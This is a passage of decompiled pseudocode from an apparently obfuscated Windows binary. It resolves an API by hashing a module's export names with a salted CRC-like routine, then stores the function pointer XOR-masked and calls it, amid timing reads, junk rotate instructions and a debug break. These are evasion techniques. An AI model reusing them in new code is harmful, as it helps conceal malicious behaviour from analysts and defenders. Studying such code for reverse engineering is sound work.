        sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
      v123 = *(_QWORD *)(v251 - 8);
    }
    sub_7FF61F55F4AC(v123);
LABEL_130:
    if ( (_DWORD)p_InLoadOrderModuleList )
      break;
    if ( (v50 & 1) != 0 )
    {
      v267 = *(_QWORD *)(v273 - 16);
      v268 = *(_QWORD *)(v273 - 8);
      v124 = *(_QWORD *)v273;
      v210 = *(_OWORD *)(v273 + 56);
      v209[2] = *(_OWORD *)(v273 + 40);
      v209[1] = *(_OWORD *)(v273 + 24);
      v209[0] = *(_OWORD *)(v273 + 8);
      v48 = *(unsigned __int16 *)(v273 + 72);
      v282 = *(_WORD *)(v273 + 78);
      v281 = *(_DWORD *)(v273 + 74);
      v275 = *(_QWORD *)(v273 + 80);
      v207 = *(_OWORD *)(v273 + 104);
      v208 = *(_OWORD *)(v273 + 120);
      v206 = *(_OWORD *)(v273 + 88);
      v45 = v273;
      v273 = v124;
      goto LABEL_23;
    }
  }
  p_InLoadOrderModuleList = 0i64;
LABEL_137:
  if ( v198 )
    sub_7FF62030E9F6(0i64);
  if ( (_BYTE)p_InLoadOrderModuleList )
  {
    v168 = sub_7FF61F55F470(32i64);
    *(_BYTE *)(v168 + 8) = 32;
    *(_DWORD *)(v168 + 16) = 1780122670;
    *(_WORD *)(v168 + 20) = 280;
    *(_QWORD *)v168 = &unk_7FF61F98AEE0;
    LOBYTE(v181) = 32;
    v180 = (void (__fastcall ***)(void *, __int64))&unk_7FF61F98AEF0;
    BYTE8(v181) = 0;
    *(_QWORD *)&v182 = v168;
    sub_7FF61F24DD60(v209, &v180);
    v169 = (__int64 *)*((_QWORD *)&v209[1] + 1);
    v170 = *(_QWORD *)&v209[2];
    *(_OWORD *)((char *)&v209[1] + 8) = 0i64;
    v171 = *((_QWORD *)&v209[0] + 1);
    v172 = *(__int64 **)&v209[1];
    *(_OWORD *)((char *)v209 + 8) = 0i64;
    *(_QWORD *)&v209[0] = &unk_7FF61F98AA68;
    v180 = (void (__fastcall ***)(void *, __int64))&unk_7FF61F98AEF0;
    if ( (_QWORD)v182 )
      (**(void (__fastcall ***)(_QWORD, __int64))v182)(v182, 1i64);
    v238 = 0;
    *(_QWORD *)&v223 = v171;
    *((_QWORD *)&v223 + 1) = v172;
    *(_QWORD *)&v224 = v169;
    v222 = &unk_7FF61F98AF00;
    *((_QWORD *)&v224 + 1) = v170;
    v173 = sub_7FF61F55F470(24i64);
    *(_BYTE *)(v173 + 8) = 1;
    LOBYTE(_RCX) = -v174;
    *(_DWORD *)(v173 + 16) = 1273154644;
    __asm { rcl     rcx, 16h }
    *(_WORD *)(v173 + 20) = 21;
    *(_QWORD *)v173 = &unk_7FF61F98AA70;
    *(_QWORD *)&v209[0] = v173;
    if ( v172 == v169 )
    {
      sub_7FF61F225570(&v223, v172, v209);
    }
    else
    {
      *(_QWORD *)&v209[0] = 0i64;
      *v172 = v173;
      *((_QWORD *)&v223 + 1) += 8i64;
    }
    if ( *(_QWORD *)&v209[0] )
      (***(void (__fastcall ****)(_QWORD, __int64))&v209[0])(*(_QWORD *)&v209[0], 1i64);
    p_InLoadOrderModuleList = v224;
    _R12 = *((_QWORD *)&v223 + 1);
    v50 = v223;
    goto LABEL_218;
  }
  v238 = 1;
  v222 = v215;
  v223 = v248;
  __rdtsc();
  v224 = v249;
  __rdtsc();
  v125 = v200;
  v126 = v201;
  v225 = v199;
  __rdtsc();
  v226 = v125;
  v227 = v126;
  v228 = v202;
  v229 = v283;
  v230 = v278;
  v231 = v279;
  v232 = v247;
  v233 = v203;
  v234 = v204;
  v235 = v205;
  v236 = v50;
  *(_DWORD *)v237 = v277[0];
  *(_DWORD *)&v237[3] = *(_DWORD *)((char *)v277 + 3);
  sub_7FF61F871010(v177, &v222, 176i64);
  if ( v179[96] != 1
    || (v127 = v178) == 0
    || *(_WORD *)v178 != 23117
    || (v128 = *(int *)(v178 + 60), *(_DWORD *)(v178 + v128) != 17744)
    || (v129 = v178 + v128, v130 = *(unsigned __int16 *)(v129 + 24), v130 != 267) && v130 != 523 )
  {
    v134 = sub_7FF61F55F470(24i64);
    *(_BYTE *)(v134 + 8) = 1;
    *(_DWORD *)(v134 + 16) = 1780122670;
    *(_WORD *)(v134 + 20) = 49;
    *(_QWORD *)v134 = &unk_7FF61F98AA70;
    BYTE8(v206) = 32;
    *(_QWORD *)&v206 = &unk_7FF61F98AEF0;
    LOBYTE(v207) = 1;
    *((_QWORD *)&v207 + 1) = v134;
    sub_7FF61F24DD60(&v222, &v206);
    goto LABEL_150;
  }
  v131 = 16 * (unsigned int)((unsigned __int16)v130 != 267);
  v50 = *(unsigned int *)(v131 + v129 + 120);
  if ( !*(_DWORD *)(v131 + v129 + 120) || (v132 = *(unsigned int *)(v178 + v50 + 24), !*(_DWORD *)(v178 + v50 + 24)) )
  {
LABEL_191:
    v165 = sub_7FF61F55F470(32i64);
    *(_BYTE *)(v165 + 8) = 32;
    *(_DWORD *)(v165 + 16) = 1780122670;
    *(_WORD *)(v165 + 20) = 66;
    *(_QWORD *)v165 = &unk_7FF61F98AEE0;
    BYTE8(v206) = 32;
    *(_QWORD *)&v206 = &unk_7FF61F98AEF0;
    LOBYTE(v207) = 0;
    *((_QWORD *)&v207 + 1) = v165;
    sub_7FF61F24DD60(&v222, &v206);
LABEL_150:
    v135 = v223;
    v136 = v224;
    v224 = 0i64;
    v223 = 0i64;
    v181 = v135;
    v182 = v136;
    v180 = (void (__fastcall ***)(void *, __int64))&unk_7FF61F98AF00;
    LOBYTE(v183) = 0;
    v222 = &unk_7FF61F98AA68;
    *(_QWORD *)&v206 = &unk_7FF61F98AEF0;
    if ( *((_QWORD *)&v207 + 1) )
      (***((void (__fastcall ****)(_QWORD, __int64))&v207 + 1))(*((_QWORD *)&v207 + 1), 1i64);
    goto LABEL_152;
  }
  v280 = v129 + v131 + 120;
  v133 = *(unsigned int *)(v178 + v50 + 32) + v178;
  _R12 = 0i64;
  while ( 1 )
  {
    p_InLoadOrderModuleList = *(unsigned int *)(v133 + 4 * _R12);
    if ( *(_DWORD *)(v133 + 4 * _R12) )
    {
      p_InLoadOrderModuleList += v127;
      v153 = sub_7FF61F871C40(p_InLoadOrderModuleList);
      if ( v153 )
      {
        v156 = -1;
        if ( v153 != 1 )
        {
          v157 = v153 & 0xFFFFFFFFFFFFFFFEui64;
          do
          {
            _R8D = *(unsigned __int8 *)p_InLoadOrderModuleList;
            v159 = _R8D ^ (unsigned __int8)v156;
            LOWORD(_R8D) = _byteswap_ulong(_R8D);
            LOBYTE(_R8D) = (char)_R8D >> 7;
            _ECX = dword_7FF61F98AAC8[v159] ^ (v156 >> 8);
            __asm { rcl     r8w, cl }
            _ECX ^= 0xFEA1C0DE;
            v155 = *(unsigned __int8 *)(p_InLoadOrderModuleList + 1) ^ (unsigned int)(unsigned __int8)_ECX;
            v154 = dword_7FF61F98AAC8[v155] ^ (_ECX >> 8);
            v156 = v154 ^ 0xFEA1C0DE;
            p_InLoadOrderModuleList += 2i64;
            v157 -= 2i64;
          }
          while ( v157 );
        }
        if ( (v153 & 1) != 0 )
        {
          v161 = *(unsigned __int8 *)p_InLoadOrderModuleList ^ (unsigned int)(unsigned __int8)v156;
          _R8 = __CFSHR__(v156 ^ (v154 - v155), v156) + ((char)(v156 ^ (v154 - v155)) >> v156) - 112 + 1;
          _ECX = v156 >> 8;
          __asm { rcr     r8b, cl }
          v154 = dword_7FF61F98AAC8[v161] ^ _ECX;
        }
        if ( v154 == 2065667947 )
          break;
      }
    }
    if ( ++_R12 == v132 )
      goto LABEL_191;
  }
  if ( (unsigned int)v132 <= (unsigned int)_R12 )
  {
LABEL_195:
    v167 = 0i64;
    goto LABEL_199;
  }
  v166 = *(unsigned int *)(v127
                         + *(unsigned int *)(v127 + v50 + 28)
                         + 4i64
                         * *(unsigned __int16 *)(v127 + *(unsigned int *)(v127 + v50 + 36) + 2i64 * (unsigned int)_R12));
  if ( (unsigned int)v166 >= (unsigned int)v50 )
  {
    if ( (unsigned int)v166 >= (int)v50 + *(_DWORD *)(v280 + 4) )
      goto LABEL_198;
    v222 = (void *)v127;
    *(_QWORD *)&v223 = v280;
    BYTE8(v223) = 0;
    HIDWORD(v223) = _R12;
    sub_7FF61F24E4F0(v177, &v180, &v222);
  }
  else
  {
    if ( !(_DWORD)v166 )
      goto LABEL_195;
LABEL_198:
    v167 = (void (__fastcall ***)(void *, __int64))(v166 + v127);
LABEL_199:
    v180 = v167;
    LOBYTE(v183) = 1;
  }
LABEL_152:
  v137 = v183;
  BYTE8(v209[2]) = v183;
  if ( (_BYTE)v183 )
  {
    v16 = (__int64)v180;
    a4 = v274;
    if ( (v183 & 1) != 0 )
      goto LABEL_172;
LABEL_161:
    *(_QWORD *)&v209[0] = &unk_7FF61F98AA68;
    v143 = (_QWORD *)*((_QWORD *)&v209[0] + 1);
    if ( *((_QWORD *)&v209[0] + 1) )
    {
      v144 = *(_QWORD **)&v209[1];
      if ( *((_QWORD *)&v209[0] + 1) != *(_QWORD *)&v209[1] )
      {
        do
        {
          if ( *v143 )
            (**(void (__fastcall ***)(_QWORD, __int64))*v143)(*v143, 1i64);
          ++v143;
        }
        while ( v143 != v144 );
        v143 = (_QWORD *)*((_QWORD *)&v209[0] + 1);
      }
      a4 = v274;
      if ( *((_QWORD *)&v209[1] + 1) - (_QWORD)v143 >= 0x1000ui64 )
      {
        if ( (unsigned __int64)v143 - *(v143 - 1) - 8 >= 0x20 )
          sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
        v143 = (_QWORD *)*(v143 - 1);
      }
      sub_7FF61F55F4AC(v143);
    }
  }
  else
  {
    v138 = (__int64 *)v182;
    v139 = (__int64 *)*((_QWORD *)&v181 + 1);
    *(_OWORD *)((char *)v209 + 8) = v181;
    *(_OWORD *)((char *)&v209[1] + 8) = v182;
    v16 = (__int64)&unk_7FF61F98AF00;
    *(_QWORD *)&v209[0] = &unk_7FF61F98AF00;
    v140 = sub_7FF61F55F470(24i64);
    *(_BYTE *)(v140 + 8) = 1;
    *(_DWORD *)(v140 + 16) = 1273154644;
    *(_WORD *)(v140 + 20) = 22;
    *(_QWORD *)v140 = &unk_7FF61F98AA70;
    v180 = (void (__fastcall ***)(void *, __int64))v140;
    if ( v139 == v138 )
    {
      sub_7FF61F225570((char *)v209 + 8, v139, &v180);
    }
    else
    {
      v180 = 0i64;
      *v139 = v140;
      *(_QWORD *)&v209[1] += 8i64;
    }
    a4 = v274;
    _CL = (char)v180;
    if ( v180 )
      (**v180)(v180, 1i64);
    p_InLoadOrderModuleList = *((_QWORD *)&v209[1] + 1);
    *(_OWORD *)((char *)&v209[1] + 8) = 0i64;
    __asm { rcl     r12, cl }
    v50 = *((_QWORD *)&v209[0] + 1);
    _R12 = *(_QWORD *)&v209[1];
    *(_OWORD *)((char *)v209 + 8) = 0i64;
    if ( (BYTE8(v209[2]) & 1) == 0 )
      goto LABEL_161;
  }
LABEL_172:
  if ( !v137 )
  {
LABEL_218:
    if ( v50 != _R12 )
    {
      v176 = (_QWORD *)v50;
      do
      {
        if ( *v176 )
          (**(void (__fastcall ***)(_QWORD, __int64))*v176)(*v176, 1i64);
        ++v176;
      }
      while ( v176 != (_QWORD *)_R12 );
    }
    if ( p_InLoadOrderModuleList - v50 >= 0x1000 )
    {
      if ( v50 - 8 - *(_QWORD *)(v50 - 8) >= 0x20 )
        sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
      v50 = *(_QWORD *)(v50 - 8);
    }
    sub_7FF61F55F4AC(v50);
    __debugbreak();
  }
  if ( v16 )
    qword_7FF61FA5BAD0 = v16 ^ 0x57B13D1AE8C91977i64;
LABEL_175:
  v38 = v266;
  v37 = ((__int64 (__fastcall *)(_QWORD, __int64, __int64, __int64, _QWORD, _QWORD))v16)(
          *(_QWORD *)(v244 + 8),
          1i64,
          v245,
          a4,
          0i64,
          0i64);
LABEL_176:
  if ( v37 < 0 )
  {
    v145 = v37;
    *(_OWORD *)((char *)v209 + 8) = 0i64;
    *((_QWORD *)&v209[1] + 1) = 0i64;
    *(_QWORD *)&v209[0] = &loc_7FF61F98AAB0;
    v146 = sub_7FF61F55F470(32i64);
    *(_BYTE *)(v146 + 8) = 18;
    *(_DWORD *)(v146 + 16) = -346932373;
    *(_WORD *)(v146 + 20) = 52;
    *(_QWORD *)v146 = &loc_7FF61F98AAB8;
    *(_DWORD *)(v146 + 24) = v145;
    *(_QWORD *)&v209[2] = v146;
    v180 = (void (__fastcall ***)(void *, __int64))v146;
    sub_7FF61F225570((char *)v209 + 8, 0i64, &v180);
    _CL = (char)v180;
    if ( v180 )
      (**v180)(v180, 1i64);
    _RAX = *((_QWORD *)&v209[1] + 1);
    __asm { rcl     cl, 0B9h }
    v150 = *(_OWORD *)((char *)v209 + 8);
    _RCX = &unk_7FF61F98AA68;
    *(_QWORD *)v38 = &unk_7FF61F98AA68;
    *(_OWORD *)(v38 + 8) = v150;
    *(_QWORD *)(v38 + 24) = _RAX;
    __asm { rcr     ax, cl }
    *(_BYTE *)(v38 + 32) = 0;
  }
  else
  {
    *(_BYTE *)(v38 + 32) = 1;
  }
  return v38;
}
